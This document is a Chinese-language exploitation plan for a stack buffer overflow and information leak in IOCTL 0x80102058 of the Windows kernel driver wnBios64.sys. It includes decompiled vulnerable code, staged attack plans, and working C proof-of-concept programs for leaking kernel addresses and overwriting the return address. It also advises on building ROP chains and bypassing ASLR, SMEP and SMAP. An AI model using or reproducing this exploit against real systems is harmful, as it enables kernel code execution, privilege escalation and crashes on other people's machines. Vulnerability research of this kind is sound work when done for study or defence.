# wnBios64.sys IOCTL 0x80102058 栈缓冲区读写利用方案

## 漏洞分析

### 代码流程

```c
case 0x80102058:
    v8 = Options;  // Options是用户控制的长度，没有边界检查！
    memmove(Src, a2->AssociatedIrp.MasterIrp, Options);  // ⚠️ 从用户输入复制到Src
    // ... 一些操作 ...
    memmove(MasterIrp, Src, v8);  // ⚠️ 从Src复制回用户输出
    a2->IoStatus.Information = v8;
    break;
```

### 关键变量

- **Src[40]**: 40字节的栈缓冲区，位于 `[rsp+90h] [rbp-88h]`
- **Options**: 用户控制的长度，**没有边界检查**
- **v8**: 保存Options的值，用于返回数据

### 漏洞特性

1. **栈缓冲区溢出**
   - 如果 `Options > 40`，`memmove(Src, MasterIrp, Options)` 会溢出
   - 可以覆盖栈上的局部变量、返回地址等

2. **信息泄露**
   - `memmove(MasterIrp, Src, v8)` 会读取Src的内容返回给用户
   - 如果 `v8 > 40`，会读取栈上的其他数据（可能包含内核地址、密钥等）

3. **读写能力**
   - **写**: `memmove(Src, MasterIrp, Options)` - 写入栈缓冲区
   - **读**: `memmove(MasterIrp, Src, v8)` - 读取栈缓冲区

## 利用场景

### 场景1: 栈缓冲区溢出（BSOD/代码执行）

**目标**: 通过溢出覆盖返回地址，实现代码执行或BSOD

**方法**:
1. 构造大于40字节的payload
2. 在payload中放置ROP链或shellcode地址
3. 覆盖返回地址

**限制**:
- 需要知道栈布局
- 需要绕过ASLR
- 需要绕过SMEP/SMAP

### 场景2: 信息泄露（内核地址）

**目标**: 读取栈上的数据，获取内核地址等信息

**方法**:
1. 使用 `Options = 40` 正常写入数据
2. 使用 `Options > 40` 读取更多数据
3. 分析返回的数据，查找内核地址模式

**优势**:
- 相对安全，不会导致BSOD
- 可以用于后续的利用

### 场景3: 局部变量覆盖

**目标**: 通过溢出覆盖局部变量，影响程序逻辑

**方法**:
1. 分析栈布局，找到关键局部变量的位置
2. 构造payload，精确覆盖这些变量
3. 触发后续代码使用被覆盖的变量

## 详细利用方案

### 方案1: 信息泄露（推荐开始）

#### 步骤1: 正常写入测试

```c
// 写入40字节数据
char input[40] = {0x41, 0x41, 0x41, ...};  // 填充可识别模式
char output[40] = {0};

DeviceIoControl(hDevice, 0x80102058, input, 40, output, 40, &bytesReturned, NULL);
// 验证: output应该等于input
```

#### 步骤2: 读取更多数据

```c
// 写入40字节，但读取更多
char input[40] = {0x41, 0x41, ...};
char output[200] = {0};  // 读取200字节

DeviceIoControl(hDevice, 0x80102058, input, 40, output, 200, &bytesReturned, NULL);
// 分析output[40..200]，查找内核地址模式
```

#### 步骤3: 分析泄露的数据

```c
// 查找内核地址模式
// 内核地址通常在: 0xFFFFF80000000000 - 0xFFFFFFFFFFFFFFFF
for (int i = 40; i < 200; i += 8) {
    ULONG64 addr = *(ULONG64*)&output[i];
    if (addr >= 0xFFFFF80000000000ULL && addr <= 0xFFFFFFFFFFFFFFFFULL) {
        printf("发现内核地址: 0x%llX\n", addr);
    }
}
```

### 方案2: 栈缓冲区溢出

#### 步骤1: 确定溢出大小

```c
// 测试不同的溢出大小
for (int size = 40; size <= 200; size += 8) {
    char payload[size];
    memset(payload, 0x41, size);
    
    // 尝试触发溢出
    DeviceIoControl(hDevice, 0x80102058, payload, size, NULL, 0, &bytesReturned, NULL);
    
    // 如果系统崩溃，记录这个size
}
```

#### 步骤2: 构造ROP链

```c
// 假设返回地址在偏移48处
char payload[200] = {0};
memset(payload, 0x41, 40);  // 填充Src缓冲区
memset(payload + 40, 0x42, 8);  // 填充其他局部变量
// 在偏移48处放置ROP gadget地址
*(ULONG64*)&payload[48] = rop_gadget_address;
```

#### 步骤3: 执行溢出

```c
DeviceIoControl(hDevice, 0x80102058, payload, 200, NULL, 0, &bytesReturned, NULL);
// 如果成功，应该触发代码执行或BSOD
```

### 方案3: 组合利用（信息泄露 + 溢出）

#### 步骤1: 信息泄露获取内核地址

```c
// 使用方案1泄露内核地址
ULONG64 kernel_base = leak_kernel_base();
```

#### 步骤2: 计算ROP gadget地址

```c
// 基于泄露的地址计算gadget地址
ULONG64 rop_gadget = kernel_base + offset_to_gadget;
```

#### 步骤3: 构造精确的溢出payload

```c
// 使用泄露的地址构造ROP链
char payload[200] = {0};
// ... 构造payload ...
*(ULONG64*)&payload[48] = rop_gadget;
```

## 实际利用代码

### 利用1: 信息泄露PoC

```c
#include <windows.h>
#include <stdio.h>

#define IOCTL_READ_WRITE 0x80102058

HANDLE OpenDevice() {
    HANDLE hDevice = CreateFileA(
        "\\\\.\\wnBios64",
        GENERIC_READ | GENERIC_WRITE,
        0,
        NULL,
        OPEN_EXISTING,
        0,
        NULL
    );
    return hDevice;
}

void TestInformationLeak() {
    HANDLE hDevice = OpenDevice();
    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open device\n");
        return;
    }
    
    printf("[*] 测试信息泄露\n");
    printf("[*] 写入40字节，读取200字节\n\n");
    
    // 构造输入数据（可识别模式）
    char input[40];
    for (int i = 0; i < 40; i++) {
        input[i] = 0x41 + (i % 26);  // 'A'-'Z'循环
    }
    
    // 读取更多数据
    char output[200] = {0};
    DWORD bytesReturned = 0;
    
    if (DeviceIoControl(hDevice, IOCTL_READ_WRITE, 
                       input, 40,
                       output, 200,
                       &bytesReturned, NULL)) {
        printf("[+] 成功读取 %d 字节\n\n", bytesReturned);
        
        // 显示前40字节（应该等于input）
        printf("[*] 前40字节（写入的数据）:\n");
        for (int i = 0; i < 40; i++) {
            printf("%02X ", (unsigned char)output[i]);
            if ((i + 1) % 16 == 0) printf("\n");
        }
        printf("\n\n");
        
        // 显示40-200字节（泄露的数据）
        printf("[*] 40-200字节（泄露的栈数据）:\n");
        for (int i = 40; i < 200; i++) {
            printf("%02X ", (unsigned char)output[i]);
            if ((i + 1) % 16 == 0) printf("\n");
        }
        printf("\n\n");
        
        // 查找内核地址
        printf("[*] 查找内核地址模式:\n");
        for (int i = 40; i < 200 - 8; i += 8) {
            ULONG64 addr = *(ULONG64*)&output[i];
            if (addr >= 0xFFFFF80000000000ULL && 
                addr <= 0xFFFFFFFFFFFFFFFFULL) {
                printf("  [+] 发现内核地址 @ 偏移%d: 0x%llX\n", i, addr);
            }
        }
    } else {
        printf("[-] DeviceIoControl failed: %d\n", GetLastError());
    }
    
    CloseHandle(hDevice);
}

int main() {
    TestInformationLeak();
    return 0;
}
```

### 利用2: 栈缓冲区溢出PoC

```c
void TestBufferOverflow() {
    HANDLE hDevice = OpenDevice();
    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open device\n");
        return;
    }
    
    printf("[*] 测试栈缓冲区溢出\n");
    printf("[!] 警告: 这可能导致系统崩溃!\n\n");
    
    // 测试不同的溢出大小
    int sizes[] = {50, 60, 80, 100, 120, 150, 200};
    
    for (int i = 0; i < sizeof(sizes)/sizeof(sizes[0]); i++) {
        int size = sizes[i];
        printf("[*] 测试溢出大小: %d 字节\n", size);
        
        char* payload = (char*)malloc(size);
        memset(payload, 0x41, size);
        
        // 在特定偏移处放置测试地址
        if (size >= 48) {
            *(ULONG64*)&payload[48] = 0x4141414141414141ULL;  // 测试覆盖返回地址
        }
        
        DWORD bytesReturned = 0;
        if (!DeviceIoControl(hDevice, IOCTL_READ_WRITE,
                            payload, size,
                            NULL, 0,
                            &bytesReturned, NULL)) {
            printf("  [-] 失败: %d\n", GetLastError());
        } else {
            printf("  [+] 成功（可能已触发溢出）\n");
        }
        
        free(payload);
        Sleep(100);  // 给系统时间恢复
    }
    
    CloseHandle(hDevice);
}
```

## 利用技巧

### 技巧1: 精确控制溢出

- 使用小步长测试（每次增加8字节）
- 记录每次测试的结果
- 找到导致BSOD的最小大小

### 技巧2: 利用信息泄露

- 多次调用，收集不同的泄露数据
- 分析数据模式，识别关键结构
- 使用泄露的地址计算其他地址

### 技巧3: 绕过保护机制

- **ASLR**: 使用信息泄露获取基址
- **SMEP**: 使用ROP链，不执行用户空间代码
- **SMAP**: 避免访问用户空间数据

## 风险评估

### 高风险操作

1. **栈缓冲区溢出**
   - 可能导致系统崩溃（BSOD）
   - 可能导致代码执行（如果成功利用）

2. **大范围溢出**
   - 可能破坏更多栈数据
   - 可能导致不可预测的行为

### 相对安全的操作

1. **信息泄露（小范围）**
   - 读取40-100字节相对安全
   - 不会导致系统崩溃

2. **正常读写（40字节）**
   - 完全安全
   - 可以用于正常功能测试

## 建议的利用顺序

1. **第一步**: 信息泄露测试（40-100字节）
   - 了解栈布局
   - 获取内核地址

2. **第二步**: 小范围溢出测试（50-80字节）
   - 测试溢出是否真的发生
   - 确定关键偏移

3. **第三步**: 精确溢出构造
   - 基于泄露的信息
   - 构造ROP链

4. **第四步**: 完整利用
   - 组合所有技术
   - 实现代码执行

## 注意事项

1. **在虚拟机中测试**
   - 使用快照功能
   - 准备好恢复

2. **逐步测试**
   - 不要一开始就尝试大范围溢出
   - 从小开始，逐步增加

3. **记录结果**
   - 记录每次测试的参数和结果
   - 分析失败的原因

4. **保护机制**
   - 注意Windows的保护机制（ASLR, SMEP, SMAP等）
   - 需要相应的绕过技术

